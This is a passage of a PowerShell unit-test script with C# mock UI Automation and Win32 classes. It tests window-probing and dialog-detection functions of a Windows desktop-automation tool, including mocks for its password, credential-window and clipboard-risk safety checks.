  public sealed class SelectionPattern {
    public static readonly AutomationPattern Pattern = new AutomationPattern("Selection");
    public int GetSelectionCalls;
    public AutomationElement[] Selected = new AutomationElement[0];
    public SelectionPattern Current { get { return this; } }
    public AutomationElement[] GetSelection() { GetSelectionCalls++; return Selected; }
  }
  public sealed class SelectionItemPattern {
    public static readonly AutomationPattern Pattern = new AutomationPattern("SelectionItem");
    public AutomationElement SelectionContainer;
    public bool IsSelected;
    public SelectionItemPattern Current { get { return this; } }
    public SelectionItemPattern Cached { get { return this; } }
    public void Select() { IsSelected = true; }
  }
  public sealed class InvokePattern {
    public static readonly AutomationPattern Pattern = new AutomationPattern("Invoke");
    public bool ThrowNotSupported;
    public int InvokeCalls;
    public void Invoke() {
      InvokeCalls++;
      if (ThrowNotSupported) throw new NotSupportedException("UIA_E_NOTSUPPORTED: legacy control does not support InvokePattern");
    }
  }
  public sealed class ValuePattern {
    public static readonly AutomationPattern Pattern = new AutomationPattern("Value");
    public string Value = "";
    public bool IsReadOnly;
    public ValuePattern Current { get { return this; } }
    public ValuePattern Cached { get { return this; } }
    public void SetValue(string v) { Value = v; }
  }
  public sealed class TogglePattern {
    public static readonly AutomationPattern Pattern = new AutomationPattern("Toggle");
    public string ToggleState = "Off";
    public TogglePattern Current { get { return this; } }
    public TogglePattern Cached { get { return this; } }
    public void Toggle() { ToggleState = ToggleState == "On" ? "Off" : "On"; }
  }
  public sealed class ExpandCollapsePattern {
    public static readonly AutomationPattern Pattern = new AutomationPattern("ExpandCollapse");
    public object ExpandCollapseState = "Collapsed";
    public ExpandCollapsePattern Current { get { return this; } }
    public ExpandCollapsePattern Cached { get { return this; } }
    public void Expand() { ExpandCollapseState = "Expanded"; }
    public void Collapse() { ExpandCollapseState = "Collapsed"; }
  }
  public sealed class ScrollItemPattern {
    public static readonly AutomationPattern Pattern = new AutomationPattern("ScrollItem");
    public int ScrollIntoViewCalls;
    public void ScrollIntoView() { ScrollIntoViewCalls++; }
  }
  public sealed class VirtualizedItemPattern {
    public static readonly AutomationPattern Pattern = new AutomationPattern("VirtualizedItem");
    public AutomationElement Target;
    public int RealizeCalls;
    public void Realize() { RealizeCalls++; if (Target != null) Target.Current.IsOffscreen = false; }
  }
  public sealed class ItemContainerPattern {
    public static readonly AutomationPattern Pattern = new AutomationPattern("ItemContainer");
    public Dictionary<string, AutomationElement> ItemsByName = new Dictionary<string, AutomationElement>(StringComparer.OrdinalIgnoreCase);
    public int FindCalls;
    public AutomationElement FindItemByProperty(AutomationElement startAfter, AutomationProperty prop, object val) {
      FindCalls++;
      if (startAfter != null) return null;
      string k = Convert.ToString(val ?? "");
      AutomationElement el;
      return ItemsByName.TryGetValue(k, out el) ? el : null;
    }
  }
  public sealed class ScrollPattern {
    public static readonly AutomationPattern Pattern = new AutomationPattern("Scroll");
    public static readonly double NoScroll = -1.0;
    public bool VerticallyScrollable = true;
    public double VerticalScrollPercent = 0.0;
    public int ScrollCalls;
    public List<List<AutomationElement>> Pages = new List<List<AutomationElement>>();
    public AutomationElement Host;
    public ScrollPattern Current { get { return this; } }
    public void Scroll(ScrollAmount h, ScrollAmount v) {
      ScrollCalls++;
      if (Pages.Count > 0 && Host != null) {
        int pageIdx = Math.Min(Pages.Count - 1, ScrollCalls);
        Host.Children.Clear();
        foreach (var ch in Pages[pageIdx]) { ch.Parent = Host; Host.Children.Add(ch); }
        VerticalScrollPercent = Pages.Count <= 1 ? 100.0 : Math.Min(100.0, (100.0 * pageIdx) / (Pages.Count - 1));
      } else {
        VerticalScrollPercent = Math.Min(100.0, VerticalScrollPercent + 20.0);
      }
    }
    public void SetScrollPercent(double h, double v) {
      VerticalScrollPercent = Math.Max(0.0, Math.Min(100.0, v));
    }
  }
  public sealed class WindowPattern {
    public static readonly AutomationPattern Pattern = new AutomationPattern("Window");
    public static readonly AutomationProperty IsModalProperty = new AutomationProperty("IsModal");
  }
  public sealed class AutomationElement {
    public static readonly AutomationProperty NameProperty = new AutomationProperty("Name");
    public static readonly AutomationProperty ClassNameProperty = new AutomationProperty("ClassName");
    public static readonly AutomationProperty AutomationIdProperty = new AutomationProperty("AutomationId");
    public static readonly AutomationProperty ControlTypeProperty = new AutomationProperty("ControlType");
    public static readonly AutomationProperty LocalizedControlTypeProperty = new AutomationProperty("LocalizedControlType");
    public static readonly AutomationProperty RuntimeIdProperty = new AutomationProperty("RuntimeId");
    public static readonly AutomationProperty BoundingRectangleProperty = new AutomationProperty("BoundingRectangle");
    public static readonly AutomationProperty IsEnabledProperty = new AutomationProperty("IsEnabled");
    public static readonly AutomationProperty IsOffscreenProperty = new AutomationProperty("IsOffscreen");
    public static readonly AutomationProperty HasKeyboardFocusProperty = new AutomationProperty("HasKeyboardFocus");
    public static readonly AutomationProperty ProcessIdProperty = new AutomationProperty("ProcessId");
    public static readonly AutomationProperty NativeWindowHandleProperty = new AutomationProperty("NativeWindowHandle");
    public static readonly AutomationProperty FrameworkIdProperty = new AutomationProperty("FrameworkId");
    public static readonly AutomationProperty IsPasswordProperty = new AutomationProperty("IsPassword");
    public static readonly AutomationProperty AcceleratorKeyProperty = new AutomationProperty("AcceleratorKey");
    public static readonly AutomationProperty AccessKeyProperty = new AutomationProperty("AccessKey");
    public static readonly AutomationProperty HelpTextProperty = new AutomationProperty("HelpText");
    public static readonly AutomationProperty ItemStatusProperty = new AutomationProperty("ItemStatus");
    public static readonly object NotSupported = new object();
    public static AutomationElement RootElement = new AutomationElement { RuntimeId = new int[] { 1, 0 } };
    public static AutomationElement FocusedElement;
    public static Dictionary<long, AutomationElement> ByHandle = new Dictionary<long, AutomationElement>();

    public ElementInfoBag Current = new ElementInfoBag();
    public ElementInfoBag Cached { get { return Current; } }
    public int[] RuntimeId = new int[] { 42, 1 };
    public bool IsModal;
    public AutomationElement Parent;
    public List<AutomationElement> Children = new List<AutomationElement>();
    public Dictionary<string, object> Patterns = new Dictionary<string, object>();
    public int FindFirstCalls;

    public void AddChild(AutomationElement c) { c.Parent = this; Children.Add(c); }
    public int[] GetRuntimeId() { return RuntimeId; }
    public AutomationElement GetUpdatedCache(CacheRequest req) { return this; }
    public object GetCachedPropertyValue(AutomationProperty p) { return GetCachedPropertyValue(p, false); }
    public object GetCachedPropertyValue(AutomationProperty p, bool ignoreDefault) {
      if (p == RuntimeIdProperty) return RuntimeId;
      if (p == WindowPattern.IsModalProperty) return IsModal;
      return null;
    }
    public object GetCurrentPropertyValue(AutomationProperty p, bool ignoreDefault) {
      return GetCachedPropertyValue(p, ignoreDefault);
    }
    public object GetCachedPattern(AutomationPattern p) {
      object o;
      return (p != null && Patterns.TryGetValue(p.Name, out o)) ? o : null;
    }
    public bool TryGetCurrentPattern(AutomationPattern p, out object pat) {
      pat = GetCachedPattern(p);
      return pat != null;
    }
    public AutomationElement FindFirst(TreeScope scope, Condition cond) {
      FindFirstCalls++;
      if (cond == null) return null;
      var q = new Queue<AutomationElement>();
      foreach (var ch in Children) q.Enqueue(ch);
      while (q.Count > 0) {
        var cur = q.Dequeue();
        if (cond.Matches(cur)) return cur;
        if (scope == TreeScope.Descendants || scope == TreeScope.Subtree) {
          foreach (var ch in cur.Children) q.Enqueue(ch);
        }
      }
      return null;
    }
    public static AutomationElement FromHandle(IntPtr h) {
      AutomationElement el;
      return ByHandle.TryGetValue(h.ToInt64(), out el) ? el : null;
    }
    public static AutomationElement FromPoint(object pt) { return FocusedElement; }
  }
  public sealed class Automation {
    public static readonly object RawViewCondition = new object();
    public static bool Compare(AutomationElement a, AutomationElement b) { return object.ReferenceEquals(a, b); }
  }
  public sealed class TreeWalker {
    public static readonly TreeWalker ControlViewWalker = new TreeWalker();
    public AutomationElement GetParent(AutomationElement el) { return el == null ? null : el.Parent; }
    public AutomationElement GetFirstChild(AutomationElement el) { return (el == null || el.Children.Count == 0) ? null : el.Children[0]; }
    public AutomationElement GetFirstChild(AutomationElement el, CacheRequest c) { return GetFirstChild(el); }
    public AutomationElement GetNextSibling(AutomationElement el) {
      if (el == null || el.Parent == null) return null;
      int idx = el.Parent.Children.IndexOf(el);
      if (idx < 0 || idx + 1 >= el.Parent.Children.Count) return null;
      return el.Parent.Children[idx + 1];
    }
    public AutomationElement GetNextSibling(AutomationElement el, CacheRequest c) { return GetNextSibling(el); }
  }
}

public static class WindowsComputerUseNative {
  public const uint BM_CLICK = 0x00F5;
  public const uint EM_SETSEL = 0x00B1;
  public const uint EM_REPLACESEL = 0x00C2;
  public const uint WM_GETTEXTLENGTH = 0x000E;
  public const uint WM_CLOSE = 0x0010;
  public const uint InputMarker = 0x44534857u;

  public struct POINT { public int x, y; }
  public struct RECT { public int left, top, right, bottom; }
  public sealed class WinRec {
    public long Hwnd;
    public uint Pid = 500;
    public string Title = "";
    public string ClassName = "AppClass";
    public bool Visible = true;
    public bool Enabled = true;
    public bool Iconic = false;
    public int Cloak = 0;
    public bool ZeroAlpha = false;
    public long Owner = 0;
    public long Parent = 0;
    public int CtrlId = 0;
    public int Style = 0;
    public string EditText = "";
    public bool ReadbackMutateMismatch = false;
    public bool CloseOnBmClick = false;
    public long SpawnOverwriteHwndOnBmClick = 0;
  }
  public sealed class DialogInspection {
    public string Kind = "file_save";
    public long OwnerHwnd;
    public bool BlocksOwner = true;
    public long FileNameEditHwnd;
    public long ConfirmButtonHwnd;
    public long CancelButtonHwnd;
    public long FileTypeComboHwnd;
    public long YesButtonHwnd;
    public long NoButtonHwnd;
    public long AddressToolbarHwnd;
  }
  public sealed class LegacyAccessibleInfo {
    public string Name;
    public string Value;
    public string DefaultAction;
    public int State;
    public bool IsProtected;
  }
  public sealed class BgraVisualStats {
    public double MeanLuminance, ContrastRange, LuminanceStdDev, MeanSaturation;
    public bool LikelyVisuallyDisabled;
  }
  public sealed class ClipboardPastejackingRisk {
    public bool Available, HasMultiline, HasAnsiEscape, HasShellPipe;
    public int Bytes;
  }
  public sealed class InputProcessInfo {
    public bool Gone;
    public bool TokenAccessDenied;
    public string ImagePath = @"C:\Apps\target.exe";
    public int? Integrity = 0x2000;
  }
  public sealed class MonitorMetrics {
    public bool Primary = true;
    public int X = 0, Y = 0, Width = 1920, Height = 1080, Dpi = 96;
  }

  public static Dictionary<long, WinRec> Wins = new Dictionary<long, WinRec>();
  public static Dictionary<long, DialogInspection> Dialogs = new Dictionary<long, DialogInspection>();
  public static Dictionary<long, long> ActiveExplorerTabs = new Dictionary<long, long>();
  public static Dictionary<long, LegacyAccessibleInfo> LegacyAcc = new Dictionary<long, LegacyAccessibleInfo>();
  public static HashSet<long> LegacyInvokeAllow = new HashSet<long>();
  public static long Front = 0;
  public static Dictionary<long, long> FocusedByRoot = new Dictionary<long, long>();
  public static Dictionary<uint, List<long>> PopupsByPid = new Dictionary<uint, List<long>>();
  public static Dictionary<long, Queue<string>> ProbeStatuses = new Dictionary<long, Queue<string>>();
  public static HashSet<long> HungWindows = new HashSet<long>();
  public static bool StopFlag = false;
  public static bool HdrFlag = false;
  public static string MockCursorKind = "hand";
  public static ClipboardPastejackingRisk MockClipRisk = new ClipboardPastejackingRisk { Available = true, HasMultiline = true, HasAnsiEscape = false, HasShellPipe = true, Bytes = 42 };
  public static int MockAutoSuggestVisibleCount = 0;

  // Counters
  public static int GetWindowTextCalls = 0;
  public static int GetClassNameCalls = 0;
  public static int GetWindowCalls = 0;
  public static int ProbeCalls = 0;
  public static List<uint> ProbeTimeouts = new List<uint>();
  public static int LegacyReadCalls = 0;
  public static int LegacyInvokeCalls = 0;
  public static int DismissAutoSuggestCalls = 0;
  public static int FocusDialogControlCalls = 0;
  public static int BmClickCalls = 0;
  public static long LastGiveForeground = 0;

  public static void Reset() {
    Wins.Clear(); Dialogs.Clear(); ActiveExplorerTabs.Clear(); LegacyAcc.Clear(); LegacyInvokeAllow.Clear();
    Front = 0; FocusedByRoot.Clear(); PopupsByPid.Clear(); ProbeStatuses.Clear(); HungWindows.Clear();
    StopFlag = false; HdrFlag = false; MockCursorKind = "hand"; MockAutoSuggestVisibleCount = 0;
    GetWindowTextCalls = 0; GetClassNameCalls = 0; GetWindowCalls = 0; ProbeCalls = 0; ProbeTimeouts.Clear();
    LegacyReadCalls = 0; LegacyInvokeCalls = 0; DismissAutoSuggestCalls = 0; FocusDialogControlCalls = 0;
    BmClickCalls = 0; LastGiveForeground = 0;
  }

  public static bool IsInputDesktopAvailable() { return true; }
  public static bool StopRequested() { return StopFlag; }
  public static bool IsWindow(IntPtr h) { return Wins.ContainsKey(h.ToInt64()); }
  public static bool IsWindowVisible(IntPtr h) { WinRec w; return Wins.TryGetValue(h.ToInt64(), out w) && w.Visible; }
  public static bool IsWindowEnabled(IntPtr h) { WinRec w; return Wins.TryGetValue(h.ToInt64(), out w) && w.Enabled; }
  public static bool IsIconic(IntPtr h) { WinRec w; return Wins.TryGetValue(h.ToInt64(), out w) && w.Iconic; }
  public static bool IsHungAppWindow(IntPtr h) { return HungWindows.Contains(h.ToInt64()); }
  public static int GetWindowCloakState(IntPtr h) { WinRec w; return Wins.TryGetValue(h.ToInt64(), out w) ? w.Cloak : 0; }
  public static bool IsZeroAlphaLayered(IntPtr h) { WinRec w; return Wins.TryGetValue(h.ToInt64(), out w) && w.ZeroAlpha; }
  public static int GetWindowLong(IntPtr h, int idx) { WinRec w; return Wins.TryGetValue(h.ToInt64(), out w) ? w.Style : 0; }
  public static int GetDlgCtrlID(IntPtr h) { WinRec w; return Wins.TryGetValue(h.ToInt64(), out w) ? w.CtrlId : 0; }
  public static IntPtr GetParent(IntPtr h) { WinRec w; return Wins.TryGetValue(h.ToInt64(), out w) ? new IntPtr(w.Parent) : IntPtr.Zero; }
  public static IntPtr GetForegroundWindow() { return new IntPtr(Front); }
  public static bool GiveForeground(IntPtr h) { LastGiveForeground = h.ToInt64(); Front = h.ToInt64(); return true; }
  public static bool InMenuMode(IntPtr h) { return false; }
  public static IntPtr FocusedWindow(IntPtr root) { long f; return FocusedByRoot.TryGetValue(root.ToInt64(), out f) ? new IntPtr(f) : IntPtr.Zero; }
  public static IntPtr GetAncestor(IntPtr h, uint f) {
    long cur = h.ToInt64();
    WinRec w;
    int guard = 0;
    while (Wins.TryGetValue(cur, out w) && w.Parent > 0 && guard++ < 10) cur = w.Parent;
    return new IntPtr(cur);
  }
  public static IntPtr GetWindow(IntPtr h, uint cmd) {
    GetWindowCalls++;
    WinRec w;
    return (cmd == 4 && Wins.TryGetValue(h.ToInt64(), out w)) ? new IntPtr(w.Owner) : IntPtr.Zero;
  }
  public static uint GetWindowThreadProcessId(IntPtr h, out uint pid) {
    WinRec w;
    pid = Wins.TryGetValue(h.ToInt64(), out w) ? w.Pid : 0u;
    return 1u;
  }
  public static int GetWindowText(IntPtr h, StringBuilder sb, int cap) {
    GetWindowTextCalls++;
    WinRec w;
    if (!Wins.TryGetValue(h.ToInt64(), out w)) return 0;
    sb.Append(w.Title ?? "");
    return sb.Length;
  }
  public static int GetClassName(IntPtr h, StringBuilder sb, int cap) {
    GetClassNameCalls++;
    WinRec w;
    if (!Wins.TryGetValue(h.ToInt64(), out w)) return 0;
    sb.Append(w.ClassName ?? "");
    return sb.Length;
  }
  public static bool GetWindowRect(IntPtr h, out RECT r) { r = new RECT { left = 0, top = 0, right = 1000, bottom = 700 }; return Wins.ContainsKey(h.ToInt64()); }
  public static IntPtr[] TopLevelWindows() {
    var list = new List<IntPtr>();
    foreach (var kv in Wins) if (kv.Value.Parent == 0) list.Add(new IntPtr(kv.Key));
    return list.ToArray();
  }
  public static long[] VisiblePopups(uint pid) {
    List<long> list;
    return PopupsByPid.TryGetValue(pid, out list) ? list.ToArray() : new long[0];
  }
  public static IntPtr FindModalBlocker(IntPtr h) {
    WinRec w;
    if (!Wins.TryGetValue(h.ToInt64(), out w) || w.Enabled) return IntPtr.Zero;
    foreach (var kv in Wins) if (kv.Value.Visible && kv.Value.Enabled && kv.Value.Owner == h.ToInt64()) return new IntPtr(kv.Key);
    return IntPtr.Zero;
  }
  public static IntPtr GetLastActivePopup(IntPtr h) { return FindModalBlocker(h); }
  public static DialogInspection InspectDialog(IntPtr h) { DialogInspection d; return Dialogs.TryGetValue(h.ToInt64(), out d) ? d : null; }
  public static IntPtr GetActiveExplorerTabHwnd(IntPtr h) { long t; return ActiveExplorerTabs.TryGetValue(h.ToInt64(), out t) ? new IntPtr(t) : IntPtr.Zero; }
  public static string ProbeWindowStatus(IntPtr h, uint ms) {
    ProbeCalls++;
    ProbeTimeouts.Add(ms);
    Queue<string> q;
    if (ProbeStatuses.TryGetValue(h.ToInt64(), out q) && q.Count > 0) return q.Dequeue();
    return Wins.ContainsKey(h.ToInt64()) ? "responsive" : "gone";
  }
  public static bool IsResponsive(IntPtr h) { return ProbeWindowStatus(h, 500u) == "responsive"; }
  public static IntPtr SendMessageTimeout(IntPtr h, uint msg, UIntPtr wp, IntPtr lp, uint f, uint to, out UIntPtr res) {
    res = UIntPtr.Zero;
    return Wins.ContainsKey(h.ToInt64()) ? new IntPtr(1) : IntPtr.Zero;
  }
  public static IntPtr SendMessageTimeoutW(IntPtr h, uint msg, IntPtr wp, string lp, uint f, uint to, out UIntPtr res) {
    res = UIntPtr.Zero;
    WinRec w;
    if (!Wins.TryGetValue(h.ToInt64(), out w)) return IntPtr.Zero;
    if (msg == EM_REPLACESEL) {
      w.EditText = w.ReadbackMutateMismatch ? ("WRONG_" + lp) : (lp ?? "");
    }
    return new IntPtr(1);
  }
  public static string ReadEditText(IntPtr h, int maxChars) {
    WinRec w;
    return Wins.TryGetValue(h.ToInt64(), out w) ? w.EditText : null;
  }
  public static bool PostMessageW(IntPtr h, uint msg, IntPtr wp, IntPtr lp) {
    WinRec w;
    if (!Wins.TryGetValue(h.ToInt64(), out w)) return false;
    if (msg == BM_CLICK) {
      BmClickCalls++;
      if (w.CloseOnBmClick && w.Parent > 0) {
        WinRec dlg;
        if (Wins.TryGetValue(w.Parent, out dlg)) dlg.Visible = false;
      }
      if (w.SpawnOverwriteHwndOnBmClick > 0) {
        WinRec ow;
        if (Wins.TryGetValue(w.SpawnOverwriteHwndOnBmClick, out ow)) {
          ow.Visible = true;
          WinRec dlg;
          if (w.Parent > 0 && Wins.TryGetValue(w.Parent, out dlg)) dlg.Enabled = false;
        }
      }
    }
    return true;
  }
  public static int DismissAutoSuggestDropdown(IntPtr d, IntPtr e) { DismissAutoSuggestCalls++; int c = MockAutoSuggestVisibleCount; MockAutoSuggestVisibleCount = 0; return c; }
  public static bool FocusNativeDialogControl(IntPtr d, IntPtr c) { FocusDialogControlCalls++; return true; }
  public static LegacyAccessibleInfo TryReadLegacyAccessibleInfo(IntPtr h, bool isPwd, int timeoutMs) {
    LegacyReadCalls++;
    if (isPwd) return null;
    LegacyAccessibleInfo info;
    return LegacyAcc.TryGetValue(h.ToInt64(), out info) ? info : null;
  }
  public static bool TryInvokeLegacyDefaultAction(IntPtr h, bool isPwd, int timeoutMs) {
    LegacyInvokeCalls++;
    if (isPwd) return false;
    return LegacyInvokeAllow.Contains(h.ToInt64());
  }
  public static BgraVisualStats AnalyzeBgraVisualDisabled(byte[] bgra, int width, int height) {
    int total = Math.Min(bgra.Length / 4, width * height);
    double sumSat = 0, minL = 255, maxL = 0;
    for (int i = 0; i < total; i++) {
      int b = bgra[i*4], g = bgra[i*4+1], r = bgra[i*4+2];
      double l = 0.299*r + 0.587*g + 0.114*b;
      if (l < minL) minL = l; if (l > maxL) maxL = l;
      int mx = Math.Max(r, Math.Max(g, b)), mn = Math.Min(r, Math.Min(g, b));
      sumSat += mx > 0 ? ((double)(mx - mn) / mx) : 0.0;
    }
    double meanSat = total > 0 ? sumSat / total : 0;
    double contrast = maxL - minL;
    return new BgraVisualStats { MeanSaturation = meanSat, ContrastRange = contrast, LikelyVisuallyDisabled = (meanSat < 0.12 && contrast < 55.0) };
  }
  public static bool IsMonitorHdrActive() { return HdrFlag; }
  public static string GetCursorKind() { return MockCursorKind; }
  public static bool IsDesktopBusyCursor() { return false; }
  public static ClipboardPastejackingRisk PeekClipboardPastejackingRisk() { return MockClipRisk; }
  public static bool InvokeMethodWithTimeout(object target, string methodName, object[] args, int timeoutMs, out object result) {
    result = null;
    if (target == null) return false;
    var mi = target.GetType().GetMethod(methodName);
    if (mi == null) return false;
    result = mi.Invoke(target, args);
    return true;
  }
  public static bool InvokeWithTimeout(Action a, int timeoutMs) { a(); return true; }
  public static InputProcessInfo ReadInputProcess(uint pid, bool img) { return new InputProcessInfo(); }
  public static int? ReadCurrentIntegrity() { return 0x2000; }
  public static MonitorMetrics[] GetMonitors() { return new MonitorMetrics[] { new MonitorMetrics() }; }
  public static int[] GetVirtualScreen() { return new int[] { 0, 0, 1920, 1080 }; }
  public static bool RequestPaint(IntPtr h) { return false; }
  public static bool PaintPending(IntPtr h) { return false; }
  public static bool GetCursorPos(out POINT p) { p = new POINT { x = 10, y = 10 }; return true; }
  public static bool SetCursorPos(int x, int y) { return true; }
  public static IntPtr WindowFromPoint(POINT p) { return new IntPtr(Front); }
}

public static class WcuInputHold {
  public static string GuardNote = "guarded";
  public static int ArmGuardCalls = 0;
  public static bool ArmGuard(long[] hwnds, long[] pids) { ArmGuardCalls++; return true; }
  public static bool Disarm() { return true; }
}
'@

# Load functions from scripts/windows-uia.ps1 with System.Windows.Automation remapped to I6Fix
$tokens = $null; $errs = $null
$ast = [System.Management.Automation.Language.Parser]::ParseFile($UiaPath, [ref]$tokens, [ref]$errs)
if ($errs.Count -gt 0) { throw "Parse errors in $UiaPath" }

$neededFns = @(
  'Get-Prop','Get-DetailLevel','Invoke-Safe','Get-ControlTypeName','Convert-Rect','Trim-SafeUtf16','Get-NativeCaps',
  'Get-RootWindow','Get-WindowProcessId','Get-ElementWindow','Get-SingleWindowInfo','Get-ModalBlockingDialog',
  'Test-IsPasswordElement','Test-Win32PasswordHwnd','Assert-NotPasswordOrCredentialTarget',
  'Test-PrivacyCurtainActive','Assert-NoPrivacyCurtain','Test-IsCredentialWindow','Assert-NotCredentialWindow',
  'Get-WindowProbeStatus','Test-WindowResponsive','Get-WindowResponsive','Assert-InputProcess','Assert-NativeInputTarget',
  'Test-InputWindow','Test-IsShellChromeWindow','Complete-BorrowedInput','Add-ActionMicroProbe',
  'Prepare-NativeDialogForConfirm','Invoke-NativeButton','Set-NativeEditText','Get-ElementReadbackText',
  'New-ElementCacheRequest','Ensure-UiaStaticRefs','Register-ObservedElement','Get-ElementValueAndSelection','Convert-ElementInfo',
  'Test-IsRecoverableUiaPatternError','Invoke-BoundedUiaPatternCall','Invoke-UiaPattern',
  'Test-IsSupportedNativeDialogClass','Resolve-NativeDialogControls','Invoke-InspectNativeDialog','Invoke-BridgeFillAndConfirm',
  'Invoke-BoundedObjectMethod','Find-VirtualizedContainerItem','Find-VirtualizedItemsInWindow',
  'Test-IsOfficeBusyRpcError','Format-RedactedExcelFormula','Resolve-OfficeComTargetSpec','Format-TableStructuredTsvAndHtml','Get-OfficeComStructuredExcerpt',
  'Resolve-LocalizedKnownFolderPath','Resolve-ExplorerBreadcrumbPath','Convert-FileLocationUrlToPath','Get-ExplorerLightweightContext',
  'Resolve-ElementScreenshotClip','Test-ElementVisualDisabledConflict','Get-ElementContainmentChain',
  'Find-InProcessCloseModalDialog','Invoke-DesktopMicroBatch','Invoke-Action'
)
$fnSet = New-Object 'System.Collections.Generic.HashSet[string]' ([StringComparer]::OrdinalIgnoreCase)
foreach ($f in $neededFns) { [void]$fnSet.Add($f) }
$fnAsts = $ast.FindAll({ param($n) $n -is [Management.Automation.Language.FunctionDefinitionAst] -and $fnSet.Contains($n.Name) }, $true)
foreach ($fa in $fnAsts) {
  $code = $fa.Extent.Text.Replace('System.Windows.Automation.', 'I6Fix.')
  Invoke-Expression $code
}

# Provide safe lightweight stubs for ancillary functions referenced by Invoke-Action / micro-probe
$script:ElementRegistry = @{}
$script:ElementGeneration = [long]1
$script:WindowCache = @{}
$script:WindowObservations = @{}
$script:ObservationOwner = $null
$script:WcuLowDisruption = $false
$script:WcuHolding = $false
$script:WcuSeries = 'i6-test'
$script:TakeoverProcessId = 0
$script:NativeEditClass = '^(?!RichEditD2DPT$)(Edit|RichEdit\w*|WindowsForms10\.EDIT\..*|WindowsForms10\.RichEdit\w*\..*)$'
$script:BatchBorrowedForeground = $null
$script:ConvertTreeCalls = 0
function Convert-Tree { $script:ConvertTreeCalls++; throw 'MUST_NOT_CALL_CONVERT_TREE' }
function Test-Failsafe { if ([WindowsComputerUseNative]::StopFlag) { throw 'WCU_USER_STOPPED: user requested stop' } }
function Has-WindowTarget { param($o) return ($null -ne (Get-Prop $o 'nativeWindowHandle' $null) -or $null -ne (Get-Prop $o 'hwnd' $null) -or $null -ne (Get-Prop $o 'windowTitle' $null)) }
function Get-ProcessImageBaseName { param([int]$ProcessId) return '' }
function Test-IsImProcess { return $false }
function Test-SameWindowFamily { param([long]$ElementHwnd, [long]$TargetHwnd) return ($ElementHwnd -eq $TargetHwnd) }
function Initialize-ChromiumPages { return $null }
function Activate-TargetIfRequested { }
function Enter-DesktopInput { return $null }
function Exit-DesktopInput { }
function Stop-InputHold { }
function Resolve-Element { param([string]$Id, $In) if ($script:ElementRegistry.ContainsKey($Id)) { return $script:ElementRegistry[$Id].element }; throw "Not found $Id" }
function Get-ExtendedFrameBounds { param([long]$Hwnd) return [ordered]@{ x = 0; y = 0; width = 1000; height = 700 } }
function Test-IsCredentialProcess { return $false }
function Test-PrivacyCurtainActive { return $false }
function Test-IsCredentialWindow { return $false }
function Assert-NotCredentialWindow { }

$res = [ordered]@{}

# ============================================================================
# T12.1: batch_window_probe honors knownHwnds (-55%+ P/Invoke savings) + safety bypasses
# ============================================================================
[WindowsComputerUseNative]::Reset()
$wTarget = New-Object WindowsComputerUseNative+WinRec; $wTarget.Hwnd = 1000; $wTarget.Pid = 500; $wTarget.Title = 'Explorer'; $wTarget.ClassName = 'CabinetWClass'
[WindowsComputerUseNative]::Wins[1000] = $wTarget
[WindowsComputerUseNative]::Front = 1000
$knownList = New-Object System.Collections.Generic.List[long]
$knownList.Add(1000)
for ($k = 1; $k -le 23; $k++) {
  $wk = New-Object WindowsComputerUseNative+WinRec; $wk.Hwnd = 2000 + $k; $wk.Pid = 600 + $k; $wk.Title = "BgWin $k"; $wk.ClassName = 'BgClass'
  [WindowsComputerUseNative]::Wins[$wk.Hwnd] = $wk
  $knownList.Add($wk.Hwnd)
}
$wNew = New-Object WindowsComputerUseNative+WinRec; $wNew.Hwnd = 3001; $wNew.Pid = 700; $wNew.Title = 'Newly Appeared'; $wNew.ClassName = 'NewWin'
[WindowsComputerUseNative]::Wins[3001] = $wNew

# Baseline WITHOUT knownHwnds
$bFull = Invoke-Action 'batch_window_probe' ([pscustomobject]@{ nativeWindowHandle = 1000; processId = 500 })
$fullPinvokes = [WindowsComputerUseNative]::GetWindowTextCalls + [WindowsComputerUseNative]::GetClassNameCalls + [WindowsComputerUseNative]::GetWindowCalls

# With knownHwnds
[WindowsComputerUseNative]::GetWindowTextCalls = 0; [WindowsComputerUseNative]::GetClassNameCalls = 0; [WindowsComputerUseNative]::GetWindowCalls = 0
$bFast = Invoke-Action 'batch_window_probe' ([pscustomobject]@{ nativeWindowHandle = 1000; processId = 500; knownHwnds = @($knownList.ToArray()) })
$fastPinvokes = [WindowsComputerUseNative]::GetWindowTextCalls + [WindowsComputerUseNative]::GetClassNameCalls + [WindowsComputerUseNative]::GetWindowCalls

Assert-True $bFast.ok 'batch_window_probe with knownHwnds ok'
Assert-True $bFast.knownHwndsHonored 'knownHwndsHonored=true'
Assert-Eq $bFast.skippedKnownCount 23 '23 known unchanged HWNDs skipped'
Assert-Eq $bFast.newWindows.Count 1 'Exactly 1 newly appeared window reported in newWindows'
Assert-Eq $bFast.newWindows[0].hwnd 3001 'New window HWND=3001'
Assert-True ($fastPinvokes -lt ($fullPinvokes * 0.45)) "P/Invokes reduced by >55% (full=$fullPinvokes fast=$fastPinvokes)"

# Bypass 1: known window becomes foreground -> inspected in full
[WindowsComputerUseNative]::Front = 2005
$bFg = Invoke-Action 'batch_window_probe' ([pscustomobject]@{ nativeWindowHandle = 1000; processId = 500; knownHwnds = @($knownList.ToArray()) })
$fgEntry = @($bFg.windows | Where-Object { $_.hwnd -eq 2005 })[0]
Assert-Eq $fgEntry.title 'BgWin 5' 'Known window promoted to foreground is fully inspected'
Assert-Eq $bFg.skippedKnownCount 22 'Only 22 skipped when 1 known became foreground'

# Bypass 2: target window becomes disabled -> full scan detects blocking #32770 even if in knownHwnds
[WindowsComputerUseNative]::Front = 1000
$wTarget.Enabled = $false
$wKnownModal = [WindowsComputerUseNative]::Wins[2003]
$wKnownModal.ClassName = '#32770'; $wKnownModal.Owner = 1000; $wKnownModal.Pid = 500; $wKnownModal.Title = 'Save As'
$bDis = Invoke-Action 'batch_window_probe' ([pscustomobject]@{ nativeWindowHandle = 1000; processId = 500; knownHwnds = @($knownList.ToArray()) })
Assert-Eq $bDis.skippedKnownCount 0 'Target disabled bypasses knownHwnds skip completely'
Assert-True ($null -ne $bDis.modalDialog -and $bDis.modalDialog.hwnd -eq 2003) 'Disabled target still catches blocking #32770'
$res.t12BatchProbeKnownHwnds = $true

# ============================================================================
# T12.2: Add-ActionMicroProbe gates CabinetWClass SelectionPattern walk
# ============================================================================
[WindowsComputerUseNative]::Reset()
$wExp = New-Object WindowsComputerUseNative+WinRec; $wExp.Hwnd = 1100; $wExp.Pid = 510; $wExp.Title = 'Docs'; $wExp.ClassName = 'CabinetWClass'
[WindowsComputerUseNative]::Wins[1100] = $wExp; [WindowsComputerUseNative]::Front = 1100

$selPat = New-Object I6Fix.SelectionPattern
